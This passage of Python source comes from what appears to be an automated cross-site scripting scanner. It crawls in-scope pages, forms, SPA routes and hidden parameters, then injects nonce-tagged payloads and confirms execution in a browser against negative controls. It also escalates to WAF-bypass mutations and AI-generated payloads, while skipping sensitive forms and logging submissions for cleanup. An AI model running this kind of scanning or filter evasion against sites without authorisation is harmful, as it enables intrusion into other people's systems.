        self._cookie_names_seen: set[str] = set()
        self._stats_lock = threading.Lock()

    def _bump(self, key: str, amount: int = 1) -> None:
        with self._stats_lock:
            self.stats[key] = self.stats.get(key, 0) + amount

    def _bypass_variants(self, finding: dict[str, Any], context: str,
                         observations: list[dict[str, Any]],
                         benign_status: int | None = None
                         ) -> list[dict[str, str]]:
        """Profile the filter and build capped tier-2 variants.

        Each variant gets a fresh canary nonce. Sets filter_profile
        on the finding either way so reports show what was learned
        even when bypass is disabled or capped at zero.
        """
        profile = profile_filter(observations,
                                 finding.get("chars") or {},
                                 benign_status)
        finding["filter_profile"] = profile
        if profile.get("waf_blocked"):
            self._bump("waf_blocked_points")
        if not self.config.bypass or \
                self.config.max_bypass_attempts <= 0:
            return []
        templates = bypass_payloads(context, "lasrnonceplaceholder",
                                    profile)
        if profile.get("tags") == "encoded":
            # Angle brackets are encoded: raw-tag mutations cannot
            # execute, only decoding-differential variants are worth
            # their attempts.
            templates = [t for t in templates if any(
                key in t["technique"] for key in
                ("entity", "url-", "srcdoc", "mxss", "polyglot"))]
        variants = []
        for entry in templates[:self.config.max_bypass_attempts]:
            nonce = "lasr" + secrets.token_hex(6)
            variants.append({
                "name": entry["name"], "technique": entry["technique"],
                "payload": entry["payload"].replace(
                    "lasrnonceplaceholder", nonce),
                "nonce": nonce})
        return variants

    # -- discovery ------------------------------------------------------
    def _add_point(self, point: InjectionPoint) -> None:
        self._points.setdefault(point.key, point)

    def _points_from_url(self, url: str) -> None:
        pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True)
        for name, _value in pairs:
            self._add_point(InjectionPoint(
                url=url, param=name, location="query", base_params=pairs))

    def _points_from_forms(self, page_url: str,
                           forms: list[dict[str, Any]]) -> None:
        for form in forms:
            if form["method"] != "get":
                continue  # POST forms are out of MVP scope
            action = _safe_urljoin(page_url, form["action"] or page_url)
            normalized = normalize_url(action)
            if not normalized or not self.scope.allows(
                    urlsplit(normalized).hostname):
                continue
            fields = form["fields"]
            for name, _value in fields:
                self._add_point(InjectionPoint(
                    url=normalized, param=name, location="form",
                    base_params=list(fields)))

    def crawl(self) -> list[str]:
        config = self.config
        queue: deque[tuple[str, int]] = deque()
        seen: set[str] = set()
        for seed in config.seeds:
            normalized = normalize_url(seed)
            if normalized and normalized not in seen:
                seen.add(normalized)
                queue.append((normalized, 0))
        crawled: list[str] = []
        while queue and len(crawled) < config.max_pages:
            url, depth = queue.popleft()
            if not self.scope.allows(urlsplit(url).hostname):
                self.stats["skipped_out_of_scope"] += 1
                continue
            try:
                result = self.fetcher.fetch(url, identity=self.planter)
            except BudgetExhausted:
                self.stats["budget_exhausted"] = True
                break
            except FetchError:
                self.stats["fetch_errors"] += 1
                continue
            crawled.append(url)
            set_cookie = result.headers.get("set-cookie") or ""
            for pair in set_cookie.split(","):
                if "=" in pair:
                    self._cookie_names_seen.add(
                        pair.split("=", 1)[0].strip())
            if "html" in result.content_type and len(self._seed_bodies) < 5:
                self._seed_bodies[result.final_url] = result.body
            self._points_from_url(url)
            if "html" not in result.content_type:
                continue
            parser = _PageParser()
            try:
                parser.feed(result.body)
            except Exception:
                continue
            self._points_from_forms(result.final_url, parser.forms)
            for form in parser.forms:
                self._collect_post_form(result.final_url, form, "static")
            if depth >= config.depth:
                continue
            for href in parser.links:
                joined = _safe_urljoin(result.final_url, href)
                normalized = normalize_url(joined)
                if not normalized:
                    continue
                if not self.scope.allows(urlsplit(normalized).hostname):
                    self.stats["skipped_out_of_scope"] += 1
                    continue
                if normalized not in seen:
                    seen.add(normalized)
                    queue.append((normalized, depth + 1))
        self.stats["pages_crawled"] = len(crawled)
        self._crawled_urls = list(crawled)
        if config.hidden_params:
            self._hidden_points(crawled)
        if config.path_append:
            for url in crawled:
                self._add_point(InjectionPoint(
                    url=url, param="(path)", location="path",
                    base_params=parse_qsl(urlsplit(url).query,
                                          keep_blank_values=True)))
        self.stats["injection_points"] = len(self._points)
        return crawled

    def _hidden_points(self, crawled: list[str]) -> None:
        templates: list[str] = []
        for url in crawled:
            template = urlunsplit(urlsplit(url)._replace(query="",
                                                         fragment=""))
            if template not in templates:
                templates.append(template)
            if len(templates) >= self.config.hidden_max_pages:
                break
        for template in templates:
            existing = {p.param for p in self._points.values()
                        if p.template == template}
            for name in HIDDEN_PARAM_WORDLIST:
                if name not in existing:
                    self._add_point(InjectionPoint(
                        url=template, param=name, location="hidden"))

    # -- probing --------------------------------------------------------
    def _confirmer_or_none(self) -> Confirmer | None:
        if not self.config.browser:
            return None
        if self._confirmer is not None:
            return self._confirmer
        if self._own_confirmer is None:
            allow_private = any(
                _is_private_host(urlsplit(seed).hostname or "")
                for seed in self.config.seeds)
            self._own_confirmer = BrowserConfirmer(
                scope=self.scope, workspace=self.config.out_dir,
                identify=self.config.identify,
                allow_private=allow_private,
                proxy_url=self.config.proxy_url)
        return self._own_confirmer

    def _confirm(self, url: str, nonce: str,
                 reset_url: str | None = None) -> dict[str, Any]:
        confirmer = self._confirmer_or_none()
        assert confirmer is not None
        self._bump("browser_confirms")
        if reset_url:
            self._bump("browser_navigations")
            if isinstance(confirmer, BrowserConfirmer):
                return confirmer(url, nonce, reset_url,
                                 wait_ms=self.config.dom_wait_ms)
            try:
                return confirmer(url, nonce, reset_url)  # type: ignore[call-arg]
            except TypeError:
                pass
        return confirmer(url, nonce)

    def _dom_browser_or_none(self) -> Any | None:
        if not self.config.browser or not (
                self.config.dom_lane or self.config.api_stored
                or self.config.postmessage or self.config.headers
                or self.config.graphql_stored or self.config.upload):
            return None
        if self._dom_browser is not None:
            return self._dom_browser
        if self._confirmer is not None:
            return None  # injected fake confirmer: no real browser
        return self._confirmer_or_none()

    def test_point(self, point: InjectionPoint) -> dict[str, Any] | None:
        """Probe one point; return a finding dict or None if no reflection."""
        marker = "lasrxss" + secrets.token_hex(4)
        probe_url = point.build_url(marker + PROBE_CHARS + marker)
        try:
            result = self.fetcher.fetch(probe_url)
        except BudgetExhausted:
            self.stats["budget_exhausted"] = True
            return None
        except FetchError:
            self.stats["fetch_errors"] += 1
            return None
        analysis = analyze_reflection(result.body, marker)
        if not analysis["reflected"]:
            return None
        finding: dict[str, Any] = {
            "url": point.template, "parameter": point.param,
            "location": point.location, "contexts": analysis["contexts"],
            "chars": analysis["chars"],
            "occurrences": analysis["occurrences"],
            "status": "reflected", "payload": None, "payload_name": None,
            "nonce": None, "signals": None, "screenshot": None,
            "negative_control": None,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }
        attempts = 0
        observations: list[dict[str, Any]] = []
        for context in analysis["contexts"]:
            if finding["status"] == "confirmed":
                break
            nonce = "lasr" + secrets.token_hex(6)
            for entry in payloads_for_context(context, nonce):
                if attempts >= self.config.max_payloads_per_point:
                    break
                attempts += 1
                payload_url = point.build_url(entry["payload"])
                try:
                    prefilter = self.fetcher.fetch(payload_url)
                except BudgetExhausted:
                    self.stats["budget_exhausted"] = True
                    return finding
                except FetchError:
                    self.stats["fetch_errors"] += 1
                    continue
                observations.append({
                    "payload": entry["payload"],
                    "status": prefilter.status,
                    "body": prefilter.body, "nonce": nonce})
                if not _payload_reflects_raw(prefilter.body,
                                             entry["payload"], nonce):
                    continue
                if finding["payload"] is None:
                    finding["payload"] = entry["payload"]
                    finding["payload_name"] = entry["name"]
                    finding["context"] = context
                    finding["probe_url"] = payload_url
                if not self.config.browser:
                    continue
                verdict = self._confirm(payload_url, nonce)
                if not verdict.get("executed"):
                    continue
                # Negative control: same point, benign value, fresh nonce
                # that appears nowhere in the page. It must not execute.
                control_nonce = "lasr" + secrets.token_hex(6)
                control = self._confirm(
                    point.build_url("lasrbenign123"), control_nonce)
                finding.update({
                    "payload": entry["payload"],
                    "payload_name": entry["name"], "context": context,
                    "probe_url": payload_url, "nonce": nonce,
                    "signals": verdict.get("signals"),
                    "screenshot": verdict.get("screenshot"),
                    "evidence_sha256": verdict.get("evidence_sha256"),
                    "negative_control": {
                        "executed": bool(control.get("executed")),
                        "nonce": control_nonce,
                    },
                    "status": "suspect" if control.get("executed")
                              else "confirmed",
                    "payload_tier": 1,
                })
                break
        finding["tier1_attempts"] = attempts
        finding["bypass_attempts"] = 0
        if finding["status"] == "reflected" and self.config.browser:
            context = (analysis["contexts"] or ["unknown"])[0]
            for entry in self._bypass_variants(
                    finding, context, observations, result.status):
                finding["bypass_attempts"] += 1
                self._bump("bypass_attempts")
                nonce = entry["nonce"]
                payload_url = point.build_url(entry["payload"])
                try:
                    prefilter = self.fetcher.fetch(payload_url)
                except BudgetExhausted:
                    self.stats["budget_exhausted"] = True
                    break
                except FetchError:
                    self.stats["fetch_errors"] += 1
                    continue
                # Confirm when the nonce came back in any form or
                # the WAF blocked it (browser may still get through
                # a variant the HTTP prefilter cannot judge).
                if nonce not in prefilter.body and \
                        prefilter.status not in _BLOCK_STATUSES:
                    continue
                verdict = self._confirm(payload_url, nonce)
                if not verdict.get("executed"):
                    continue
                control_nonce = "lasr" + secrets.token_hex(6)
                control = self._confirm(
                    point.build_url("lasrbenign123"), control_nonce)
                finding.update({
                    "payload": entry["payload"],
                    "payload_name": entry["name"], "context": context,
                    "probe_url": payload_url, "nonce": nonce,
                    "signals": verdict.get("signals"),
                    "screenshot": verdict.get("screenshot"),
                    "evidence_sha256": verdict.get("evidence_sha256"),
                    "negative_control": {
                        "executed": bool(control.get("executed")),
                        "nonce": control_nonce},
                    "status": "suspect" if control.get("executed")
                              else "confirmed",
                    "payload_tier": 2,
                    "bypass_technique": entry["technique"],
                })
                if finding["status"] == "confirmed":
                    self._bump("bypass_confirmed")
                break
        else:
            self._bypass_variants(finding,
                                  (analysis["contexts"]
                                   or ["unknown"])[0],
                                  observations, result.status)
        if finding["status"] == "reflected" and self.config.ai_fallback \
                and self.config.browser:
            self._ai_fallback_point(point, finding, analysis,
                                    observations)
        return finding

    def _ai_fallback_point(self, point: InjectionPoint,
                           finding: dict[str, Any],
                           analysis: dict[str, Any],
                           observations: list[dict[str, Any]]) -> None:
        """Tier-3 AI payloads after deterministic ladders failed."""
        if self._ai_calls_used >= self.config.ai_max_calls:
            finding["ai_fallback"] = {"stop_reason": "max_calls",
                                      "attempts": 0, "calls": 0}
            return
        if self._ai_client is None:
            ai_config = XssAiConfig.from_env(
                max_calls=self.config.ai_max_calls,
                max_attempts=self.config.ai_max_attempts,
                oob_base=self.config.oob_url or "")
            self._ai_client = XssAiClient(ai_config)
        context = (analysis["contexts"] or ["unknown"])[0]
        snippet = ""
        for obs in observations:
            if obs.get("nonce") and obs["nonce"] in (obs.get("body") or ""):
                body = obs["body"]
                idx = body.index(obs["nonce"])
                snippet = body[max(0, idx - 200):idx + 200]
                break
        ctx = XssPointContext.from_finding(finding, context=context,
                                           snippet=snippet)

        def try_payload(payload: str, nonce: str,
                        template: str) -> dict[str, Any]:
            self._bump("ai_attempts")
            url = point.build_url(payload)
            verdict = self._confirm(url, nonce)
            if not verdict.get("executed"):
                return {"executed": False}
            control_nonce = "lasr" + secrets.token_hex(6)
            control = self._confirm(point.build_url("lasrbenign123"),
                                    control_nonce)
            executed = not control.get("executed")
            if executed:
                finding.update({
                    "payload": payload, "payload_name": "ai-fallback",
                    "context": context, "probe_url": url,
                    "nonce": nonce, "signals": verdict.get("signals"),
                    "screenshot": verdict.get("screenshot"),
                    "evidence_sha256": verdict.get("evidence_sha256"),
                    "negative_control": {
                        "executed": False, "nonce": control_nonce},
                    "status": "confirmed", "payload_tier": 3})
                self._bump("ai_confirmed")
            return {"executed": executed}

        result = run_ai_fallback(
            ctx, try_payload, client=self._ai_client,
            canary_js=xss_canary_js, deterministic_failed=True)
        self._ai_calls_used += int(getattr(result, "calls_made", 0) or 0)
        self.stats["ai_calls"] = self._ai_calls_used
        finding["ai_fallback"] = result.to_dict()


    # -- Phase 2: SPA discovery ------------------------------------------
    def discover_spa(self) -> list[DomPoint]:
        """Mine bundles + rendered page for routes; build DOM points.

        Also runs for the API lane alone (--no-dom --api-stored):
        bundle/network API paths and SPA routes feed API discovery,
        only DOM point probing is skipped.
        """
        if not self.config.dom_lane and not self.config.api_stored \
                and not self.config.postmessage \
                and not self.config.graphql_stored:
            return []
        routes: set[str] = set()
        route_params: dict[str, set[str]] = {}
        api_paths: set[str] = set()
        bundle_routes: set[str] = set()
        rendered_routes: set[str] = set()

        script_urls: list[str] = []
        for page_url, body in self._seed_bodies.items():
            parser = _PageParser()
            try:
                parser.feed(body)
            except Exception:
                continue
            for src in parser.scripts:
                joined = _safe_urljoin(page_url, src)
                host = urlsplit(joined).hostname
                if host and self.scope.allows(host) \
                        and joined not in script_urls:
                    script_urls.append(joined)
        for script_url in script_urls[:self.config.max_bundles]:
            try:
                result = self.fetcher.fetch(
                    script_url, max_bytes=self.config.max_bundle_bytes)
            except BudgetExhausted:
                self.stats["budget_exhausted"] = True
                break
            except FetchError:
                self.stats["fetch_errors"] += 1
                continue
            self.discovery["bundles_fetched"] += 1
            self.discovery["bundle_bytes"] += len(result.body)
            mined = mine_routes_from_bundle(result.body)
            msg_info = mine_message_listeners(result.body)
            self._bundle_message_info["listeners"] += \
                msg_info["listeners"]
            self._bundle_message_info["origin_check"] = bool(
                self._bundle_message_info["origin_check"]
                or msg_info["origin_check"])
            self._bundle_message_info["sink_hint"] = bool(
                self._bundle_message_info["sink_hint"]
                or msg_info["sink_hint"])
            bundle_routes |= mined["routes"]
            api_paths |= mined["api_paths"]
            for route, params in mined["route_params"].items():
                route_params.setdefault(route, set()).update(params)
        routes |= bundle_routes

        browser = self._dom_browser_or_none()
        if browser is not None:
            self._browser_set_identity(self.planter,
                                       self.config.seeds[0])
            for seed in self.config.seeds[:3]:
                self.stats["browser_navigations"] += 1
                try:
                    found = browser.discover(
                        seed, wait_ms=self.config.dom_wait_ms)
                except Exception:
                    self.stats["fetch_errors"] += 1
                    continue
                self.discovery["rendered_links"] += len(found.get("links") or [])
                self.discovery["rendered_forms"] += len(found.get("forms") or [])
                self.discovery["network_urls"] += len(
                    found.get("network_urls") or [])
                for link in found.get("links") or []:
                    href = link.get("href") if isinstance(link, dict) else None
                    if not href:
                        continue
                    parts = urlsplit(href)
                    if not parts.hostname or not self.scope.allows(
                            parts.hostname):
                        continue
                    if parts.fragment.startswith("/"):
                        route = parts.fragment[1:].split("?")[0].strip("/")
                        if _valid_route(route):
                            rendered_routes.add(route)
                            frag_query = parts.fragment.split("?", 1)
                            if len(frag_query) == 2:
                                for name, _v in parse_qsl(frag_query[1]):
                                    route_params.setdefault(
                                        route, set()).add(name)
                    normalized = normalize_url(href)
                    if normalized:
                        self._points_from_url(normalized)
                for form in found.get("forms") or []:
                    inputs = [i for i in form.get("inputs") or []
                              if isinstance(i, dict) and i.get("name")]
                    if str(form.get("method", "GET")).upper() == "POST":
                        self._collect_post_form(seed, {
                            "action": form.get("action") or seed,
                            "method": "post",
                            "enctype": form.get("enctype") or
                            "application/x-www-form-urlencoded",
                            "fields": [(i["name"],
                                        str(i.get("value") or ""))
                                       for i in inputs],
                            "field_types": [str(i.get("type") or "text")
                                            for i in inputs]},
                            "rendered")
                        continue
                    fields = [(i.get("name"), str(i.get("value") or ""))
                              for i in inputs]
                    self._points_from_forms(seed, [{
                        "action": form.get("action") or seed,
                        "method": "get", "fields": fields}])
                for net_url in found.get("network_urls") or []:
                    parts = urlsplit(net_url)
                    if parts.hostname and self.scope.allows(parts.hostname) \
                            and ("/rest/" in parts.path
                                 or "/api/" in parts.path):
                        api_paths.add(parts.path)
                        normalized = normalize_url(net_url)
                        if normalized:
                            self._points_from_url(normalized)
        routes |= rendered_routes
        self._api_paths_discovered |= api_paths
        routes = set(sorted(routes)[:self.config.max_routes])
        self._spa_routes = sorted(routes)
        self.discovery.update({
            "routes_bundle": len(bundle_routes),
            "routes_rendered": len(rendered_routes),
            "routes_total": len(routes),
            "api_paths": len(api_paths),
            "routes": sorted(routes),
            "route_params": {r: sorted(ps) for r, ps
                             in sorted(route_params.items())
                             if r in routes},
        })
        if not self.config.dom_lane:
            return []
        return self._dom_points(routes, route_params)

    def _dom_points(self, routes: set[str],
                    route_params: dict[str, set[str]]) -> list[DomPoint]:
        bases: list[str] = []
        for seed in self.config.seeds:
            parts = urlsplit(seed)
            base = urlunsplit((parts.scheme, parts.netloc,
                               parts.path or "/", "", ""))
            if base not in bases and parts.hostname and \
                    self.scope.allows(parts.hostname):
                bases.append(base)
        points: dict[tuple[str, str, str, str], DomPoint] = {}

        def add(point: DomPoint) -> None:
            points.setdefault(point.key, point)

        def hint(route: str) -> int:
            return 0 if any(h in route for h in _DOM_ROUTE_HINTS) else 1

        # 1. Associated params first: strongest evidence.
        for route in sorted(route_params, key=lambda r: (hint(r), r)):
            if route not in routes:
                continue
            for base in bases:
                for param in sorted(route_params[route]):
                    add(DomPoint(base, route, param,
                                 "dom-fragment-query", "bundle-assoc"))
                    add(DomPoint(base, route, param,
                                 "dom-query", "bundle-assoc"))
        # 2. Hint routes with common params, then plain fragment.
        for route in sorted(routes, key=lambda r: (hint(r), r)):
            if hint(route):
                continue
            for base in bases:
                for param in DOM_COMMON_PARAMS:
                    if param not in route_params.get(route, set()):
                        add(DomPoint(base, route, param,
                                     "dom-fragment-query", "common"))
                add(DomPoint(base, route, None, "dom-fragment", "common"))
        # 3. Remaining routes with the most common params only.
        for route in sorted(routes):
            if not hint(route):
                continue
            for base in bases:
                for param in ("q", "id", "name"):
                    if param not in route_params.get(route, set()):
                        add(DomPoint(base, route, param,
                                     "dom-fragment-query", "common"))
        ordered = list(points.values())[:self.config.max_dom_points]
        self.stats["dom_points"] = len(ordered)
        return ordered

    def test_dom_point(self, point: DomPoint) -> dict[str, Any] | None:
        """Marker-probe one DOM point; ladder only where marker lands.

        Rule: payload ladder runs when the marker lands in the DOM, or
        when the marker check is inconclusive (browser error) on a
        bundle-associated point. Confirmed requires xss_probe
        executed=true plus a clean benign negative control.
        """
        browser = self._dom_browser_or_none()
        if browser is None:
            return None
        marker = "lasrdom" + secrets.token_hex(4)
        self._bump("dom_marker_probed")
        self._bump("browser_navigations")
        try:
            probe = browser.marker(
                point.build_url(marker), marker,
                reset_url=point.base_url,
                wait_ms=self.config.dom_wait_ms)
        except Exception as exc:
            probe = {"landed": None, "context": None,
                     "error": f"{type(exc).__name__}: {exc}"}
        landed = probe.get("landed")
        if landed:
            self._bump("dom_marker_landed")
        elif landed is None:
            self._bump("dom_marker_inconclusive")
            if point.source != "bundle-assoc":
                return None
        else:
            return None
        finding: dict[str, Any] = {
            "type": "dom", "url": point.template,
            "route": point.route,
            "parameter": point.param or "(fragment)",
            "location": point.location, "source": point.source,
            "contexts": ["dom"], "chars": {}, "occurrences": 1,
            "marker_landing": probe.get("context"),
            "marker_error": probe.get("error"),
            "status": "reflected", "payload": None, "payload_name": None,
            "nonce": None, "signals": None, "screenshot": None,
            "negative_control": None,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }
        attempts = 0
        while attempts < self.config.max_payloads_per_point:
            nonce = "lasr" + secrets.token_hex(6)
            progressed = False
            for entry in dom_payloads(nonce):
                if attempts >= self.config.max_payloads_per_point:
                    break
                attempts += 1
                progressed = True
                payload_url = point.build_url(entry["payload"])
                verdict = self._confirm(payload_url, nonce,
                                        reset_url=point.base_url)
                if not verdict.get("executed"):
                    continue
                control_nonce = "lasr" + secrets.token_hex(6)
                control = self._confirm(
                    point.build_url("lasrbenign123"), control_nonce,
                    reset_url=point.base_url)
                finding.update({
                    "payload": entry["payload"],
                    "payload_name": entry["name"], "context": "dom",
                    "probe_url": payload_url, "nonce": nonce,
                    "signals": verdict.get("signals"),
                    "screenshot": verdict.get("screenshot"),
                    "evidence_sha256": verdict.get("evidence_sha256"),
                    "negative_control": {
                        "executed": bool(control.get("executed")),
                        "nonce": control_nonce},
                    "status": "suspect" if control.get("executed")
                              else "confirmed",
                    "payload_tier": 1, "tier1_attempts": attempts,
                    "bypass_attempts": 0,
                })
                self._bypass_variants(finding, "dom", [])
                return finding
            if not progressed:
                break
            break  # one nonce ladder pass; entries already fresh-nonced
        finding["tier1_attempts"] = attempts
        finding["bypass_attempts"] = 0
        # DOM sink sanitizers (Angular/DOMPurify style) get the
        # tier-2 mutation ladder; profile is unknown from browser
        # alone, so generic families run under the cap.
        for entry in self._bypass_variants(finding, "dom", []):
            finding["bypass_attempts"] += 1
            self._bump("bypass_attempts")
            nonce = entry["nonce"]
            payload_url = point.build_url(entry["payload"])
            verdict = self._confirm(payload_url, nonce,
                                    reset_url=point.base_url)
            if not verdict.get("executed"):
                continue
            control_nonce = "lasr" + secrets.token_hex(6)
            control = self._confirm(
                point.build_url("lasrbenign123"), control_nonce,
                reset_url=point.base_url)
            finding.update({
                "payload": entry["payload"],
                "payload_name": entry["name"], "context": "dom",
                "probe_url": payload_url, "nonce": nonce,
                "signals": verdict.get("signals"),
                "screenshot": verdict.get("screenshot"),
                "evidence_sha256": verdict.get("evidence_sha256"),
                "negative_control": {
                    "executed": bool(control.get("executed")),
                    "nonce": control_nonce},
                "status": "suspect" if control.get("executed")
                          else "confirmed",
                "payload_tier": 2,
                "bypass_technique": entry["technique"],
            })
            if finding["status"] == "confirmed":
                self._bump("bypass_confirmed")
            break
        return finding

    # -- Phase 3: identities, POST forms, stored lane --------------------
    _SENSITIVE_FORM_HINTS = ("login", "logout", "sign-in", "signin",
                             "delete", "remove", "password", "reset",
                             "checkout", "payment", "transfer")

    def _collect_post_form(self, page_url: str, form: dict[str, Any],
                           source: str) -> None:
        if str(form.get("method") or "").lower() != "post":
            return
        action = _safe_urljoin(page_url, form.get("action") or page_url)
        parts = urlsplit(action)
        if not parts.hostname or not self.scope.allows(parts.hostname):
            self.stats["skipped_out_of_scope"] += 1
            return
        enctype = str(form.get("enctype")
                      or "application/x-www-form-urlencoded").lower()
        fields_raw = list(form.get("fields") or [])
        types = list(form.get("field_types") or [])
        fields = [(str(name), str(value),
                   str(types[i]).lower() if i < len(types) else "text")
                  for i, (name, value) in enumerate(fields_raw)]
        action_path = parts.path.lower()
        if any(hint in action_path for hint in self._SENSITIVE_FORM_HINTS) \
                or any(ftype == "password" for _n, _v, ftype in fields):
            self._bump("post_forms_skipped_sensitive")
            return
        post_form = PostForm(page_url=page_url, action=action,
                             fields=fields, enctype=enctype,
                             source=source)
        if "multipart" in enctype:
            if self.config.upload and any(
                    ftype == "file" for _n, _v, ftype in fields):
                self._upload_forms.setdefault(post_form.key, post_form)
            else:
                self._bump("post_forms_skipped_multipart")
            return
        if not post_form.injectable_fields():
            return
        self._post_forms.setdefault(post_form.key, post_form)

    def _identity_label(self, label: str | None) -> str:
        return label if label else "anonymous"

    def _identity_cookies(self, label: str | None,
                          url: str) -> list[dict[str, Any]]:
        """Browser cookie dicts for one identity (values never reported)."""
        if not label or self.identities is None:
            return []
        host = urlsplit(url).hostname or ""
        self.identities.seed_cookies(label, url)
        out: list[dict[str, Any]] = []
        seen: set[str] = set()
        for cookie in list(self.identities.jar_for(label)):
            domain = str(cookie.domain or "").lstrip(".").lower()
            if host and domain and domain != host \
                    and not host.endswith("." + domain):
                continue
            if cookie.name in seen:
                continue
            seen.add(cookie.name)
            out.append({"name": cookie.name, "value": cookie.value,
                        "domain": cookie.domain or host,
                        "path": cookie.path or "/",
                        "secure": bool(cookie.secure)})
        return out

    def _browser_set_identity(self, label: str | None,
                              origin_url: str) -> None:
        """Point the shared browser context at one identity.

        No-op for injected fake confirmers without set_identity, and
        when the browser already carries this identity.
        """
        if self._browser_identity == (label or "anonymous"):
            return
        confirmer = self._confirmer_or_none()
        setter = getattr(confirmer, "set_identity", None)
        if setter is None:
            self._browser_identity = label or "anonymous"
            return
        local_storage: dict[str, str] = {}
        origin_parts = urlsplit(origin_url)
        if origin_parts.scheme and origin_parts.netloc:
            origin_key = (
                f"{origin_parts.scheme.lower()}://"
                f"{origin_parts.netloc.lower()}")
            origin_entries = (
                self._identity_local_storage.get(label or "", {})
                .get(origin_key)
            )
            if origin_entries:
                local_storage.update(origin_entries)
        token = self._api_tokens.get(label or "")
        if token:
            key = str(self._api_config_data.get("token_storage_key")
                      or "token")
            local_storage[key] = token
        try:
            setter(self._identity_cookies(label, origin_url), origin_url,
                   local_storage)
        except TypeError:
            try:
                setter(self._identity_cookies(label, origin_url),
                       origin_url)
            except Exception:
                pass
        except Exception:
            pass
        self._browser_identity = label or "anonymous"

    def _post_confirm(self, form: PostForm, field: str, payload: str,
                      nonce: str) -> dict[str, Any] | None:
        confirmer = self._confirmer_or_none()
        if confirmer is None:
            return None
        probe = getattr(confirmer, "post_probe", None)
        if probe is None:
            return None  # fake confirmer cannot submit forms
        self._browser_set_identity(self.planter, form.page_url)
        self._bump("browser_confirms")
        self._bump("browser_navigations")
        try:
            return probe(form.page_url, form.action,
                         form.build_fields(field, payload), nonce)
        except Exception as exc:
            return {"executed": False,
                    "error": f"{type(exc).__name__}: {exc}"}

    def test_post_point(self, form: PostForm,
                        field: str) -> dict[str, Any] | None:
        """POST-reflected check for one form field."""
        marker = "lasrxss" + secrets.token_hex(4)
        try:
            result = self.fetcher.post(
                form.action,
                form.build_fields(field, marker + PROBE_CHARS + marker),
                identity=self.planter)
        except BudgetExhausted:
            self.stats["budget_exhausted"] = True
            return None
        except FetchError:
            self.stats["fetch_errors"] += 1
            return None
        self._record_post_submission(form, field, "post-marker",
                                     marker, result.status)
        analysis = analyze_reflection(result.body, marker)
        if not analysis["reflected"]:
            return None
        finding: dict[str, Any] = {
            "type": "post-reflected", "url": form.action,
            "page_url": form.page_url, "parameter": field,
            "location": "post-form", "contexts": analysis["contexts"],
            "chars": analysis["chars"],
            "occurrences": analysis["occurrences"],
            "status": "reflected", "payload": None, "payload_name": None,
            "nonce": None, "signals": None, "screenshot": None,
            "negative_control": None,
            "identity": self._identity_label(self.planter),
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }
        attempts = 0
        observations: list[dict[str, Any]] = []
        for context in analysis["contexts"]:
            if finding["status"] in ("confirmed", "suspect"):
                break
            nonce = "lasr" + secrets.token_hex(6)
            for entry in payloads_for_context(context, nonce):
                if attempts >= self.config.max_payloads_per_point:
                    break
                attempts += 1
                try:
                    prefilter = self.fetcher.post(
                        form.action,
                        form.build_fields(field, entry["payload"]),
                        identity=self.planter)
                except BudgetExhausted:
                    self.stats["budget_exhausted"] = True
                    return finding
                except FetchError:
                    self.stats["fetch_errors"] += 1
                    continue
                self._record_post_submission(
                    form, field, "post-payload", nonce, prefilter.status)
                observations.append({
                    "payload": entry["payload"],
                    "status": prefilter.status,
                    "body": prefilter.body, "nonce": nonce})
                if not _payload_reflects_raw(prefilter.body,
                                             entry["payload"], nonce):
                    continue
                if finding["payload"] is None:
                    finding.update({"payload": entry["payload"],
                                    "payload_name": entry["name"],
                                    "context": context,
                                    "probe_url": form.action})
                if not self.config.browser:
                    continue
                self._record_post_submission(
                    form, field, "post-payload-browser", nonce, 0)
                verdict = self._post_confirm(form, field,
                                             entry["payload"], nonce)
                if not verdict or not verdict.get("executed"):
                    continue
                control_nonce = "lasr" + secrets.token_hex(6)
                self._record_post_submission(
                    form, field, "post-benign", "lasrbenign123", 0)
                control = self._post_confirm(form, field,
                                             "lasrbenign123",
                                             control_nonce) or {}
                finding.update({
                    "payload": entry["payload"],
                    "payload_name": entry["name"], "context": context,
                    "probe_url": form.action, "nonce": nonce,
                    "signals": verdict.get("signals"),
                    "screenshot": verdict.get("screenshot"),
                    "evidence_sha256": verdict.get("evidence_sha256"),
                    "negative_control": {
                        "executed": bool(control.get("executed")),
                        "nonce": control_nonce},
                    "status": "suspect" if control.get("executed")
                              else "confirmed",
                    "payload_tier": 1,
                })
                break
        finding["tier1_attempts"] = attempts
        finding["bypass_attempts"] = 0
        if finding["status"] == "reflected" and self.config.browser:
            context = (analysis["contexts"] or ["unknown"])[0]
            for entry in self._bypass_variants(
                    finding, context, observations, result.status):
                finding["bypass_attempts"] += 1
                self._bump("bypass_attempts")
                nonce = entry["nonce"]
                try:
                    prefilter = self.fetcher.post(
                        form.action,
                        form.build_fields(field, entry["payload"]),
                        identity=self.planter)
                except BudgetExhausted:
                    self.stats["budget_exhausted"] = True
                    break
                except FetchError:
                    self.stats["fetch_errors"] += 1
                    continue
                self._record_post_submission(
                    form, field, "post-bypass", nonce, prefilter.status)
                if nonce not in prefilter.body and \
                        prefilter.status not in _BLOCK_STATUSES:
                    continue
                self._record_post_submission(
                    form, field, "post-bypass-browser", nonce, 0)
                verdict = self._post_confirm(form, field,
                                             entry["payload"], nonce)
                if not verdict or not verdict.get("executed"):
                    continue
                control_nonce = "lasr" + secrets.token_hex(6)
                self._record_post_submission(
                    form, field, "post-benign", "lasrbenign123", 0)
                control = self._post_confirm(form, field,
                                             "lasrbenign123",
                                             control_nonce) or {}
                finding.update({
                    "payload": entry["payload"],
                    "payload_name": entry["name"], "context": context,
                    "probe_url": form.action, "nonce": nonce,
                    "signals": verdict.get("signals"),
                    "screenshot": verdict.get("screenshot"),
                    "evidence_sha256": verdict.get("evidence_sha256"),
                    "negative_control": {
                        "executed": bool(control.get("executed")),
                        "nonce": control_nonce},
                    "status": "suspect" if control.get("executed")
                              else "confirmed",
                    "payload_tier": 2,
                    "bypass_technique": entry["technique"],
                })
                if finding["status"] == "confirmed":
                    self._bump("bypass_confirmed")
                break
        else:
            self._bypass_variants(finding,
                                  (analysis["contexts"]
                                   or ["unknown"])[0],
                                  observations, result.status)
        return finding

    def _stored_plant_count(self) -> int:
        return sum(1 for plant in self.plants
                   if plant["kind"] in ("marker", "payload",
                                        "negative-control"))

    def _record_post_submission(self, form: PostForm, field: str,
                                kind: str, token: str,
                                status_code: int) -> None:
        """POST probing can create records on stored backends; record
        every submission so cleanup/reporting covers it too."""
        self.plants.append({
